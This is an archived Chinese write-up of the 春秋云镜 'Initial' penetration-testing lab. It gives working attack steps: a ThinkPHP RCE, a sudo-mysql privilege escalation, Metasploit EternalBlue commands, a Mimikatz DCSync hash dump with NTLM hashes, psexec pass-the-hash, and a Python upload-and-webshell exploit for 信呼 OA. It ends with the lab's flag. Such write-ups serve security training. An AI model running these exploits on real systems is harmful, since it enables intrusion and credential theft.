---
title: 渗透记录：春秋云镜 Initial
author: nvme0n1p
blog_name: 溴化锂的笔记本
blog_url: https://nvme0n1p.dev/
source_url: https://nvme0n1p.dev/posts/pentesting-initial
published_at: '2025-04-12'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- 技术
summary: 结果一下子做了两个
license: 版权归原作者所有
content_hash: sha256:a9f51704b4e45997943c39a3da42a733e8706db5e94e58fb2b2d7a40830d0a21
---

> **原文标题**：渗透记录：春秋云镜 Initial
> **作者 / 博客**：nvme0n1p（[溴化锂的笔记本](https://nvme0n1p.dev/)）
> **原文链接**：<https://nvme0n1p.dev/posts/pentesting-initial>
> **发布日期**：2025-04-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> ☝

> 用时50min

> 这个月不做了， 生活费干没了😭

### 公网 （flag1）

看图标是个Thinkphp。扫一下直接打5023rce。

![](./images/01.webp)

传马，连antsword。

进去权限不够，搜了下，sudo可以用。

sudo -l 看下：sql提权

![](./images/02.webp)

```powershell
sudo mysql -e '\! command'
```

上meterpreter，root权限

然后第一部分flag

![](./images/03.webp)

### ms17_010 + 域控 + pth（flag3）

> 🤔

> 还真别说，在学校内网里我也扫到了好几台有**永恒之蓝**洞的主机

进去fscan扫到1.21是17010, msf一把梭了。

但是这个确实很难一次成功，非常好网络环境。

```powershell
search ms17_010
use 0
set RHOSTS 172.22.1.21
set payload windows/x64/meterpreter/bind_tcp_uuid
run
```

![](./images/04.webp)

是system，然后刚好是dc。所以dump hash，然后可以pth到另一台直接连了。

```powershell
load kiwi
kiwi_cmd "lsadump::dcsync /domain:xiaorang.lab /all /csv" exit
```

```powershell
[DC] 'xiaorang.lab' will be the domain
[DC] 'DC01.xiaorang.lab' will be the DC server
[DC] Exporting domain 'xiaorang.lab'
[rpc] Service  : ldap
[rpc] AuthnSvc : GSS_NEGOTIATE (9)
502	krbtgt	fb812eea13a18b7fcdb8e6d67ddc205b	514
1106	Marcus	e07510a4284b3c97c8e7dee970918c5c	512
1107	Charles	f6a9881cd5ae709abb4ac9ab87f24617	512
1000	DC01$	4910530c38fa8109f5ad479b16000942	532480
500	Administrator	10cf89a850fb1cdbe6bb432b859164c8	512
1104	XIAORANG-OA01$	375287d4671ca0a03d584590775c2823	4096
1108	XIAORANG-WIN7$	fbafe1571e1012b1f6fc93c363275b97	4096
```

于是走impacket的psexec

```powershell
proxychains4 -q python examples/psexec.py -hashes :10cf89a850fb1cdbe6bb432b859164c8 xiaorang.lab/administrator@172.22.1.2 -codec gbk
```

![](./images/05.webp)

### 信呼协同办公系统

是个nday。配好代理，上传一个马，antsword连上

```python
import requests

session = requests.session()

url_pre = 'http://172.22.1.18/'
url1 = url_pre + '?a=check&m=login&d=&ajaxbool=true&rnd=533953'
url2 = url_pre + '/index.php?a=upfile&m=upload&d=public&maxsize=100&ajaxbool=true&rnd=798913'
url3 = url_pre + '/task.php?m=qcloudCos|runt&a=run&fileid=11'

data1 = {
    'rempass': '0',
    'jmpass': 'false',
    'device': '1625884034525',
    'ltype': '0',
    'adminuser': 'YWRtaW4=',
    'adminpass': 'YWRtaW4xMjM=',
    'yanzm': ''
}

r = session.post(url1, data=data1)
r = session.post(url2, files={'file': open('1.php', 'r+')})

filepath = str(r.json()['filepath'])
filepath = "/" + filepath.split('.uptemp')[0] + '.php'
id = r.json()['id']
print(id)
print(filepath)
url3 = url_pre + f'/task.php?m=qcloudCos|runt&a=run&fileid={id}'

r = session.get(url3)
r = session.get(url_pre + filepath + "?1=system('dir');")
print(r.text)
```

这个甚至不用提权，很好啊

![](./images/06.webp)

### EOF

完整flag

`flag{60b53231-2ce3-4813-87d4-e8f88d0d43d6}`

确实挺入门的一个题，有渗透，横向移动的内容，非常适合新手，也挺有意思的。
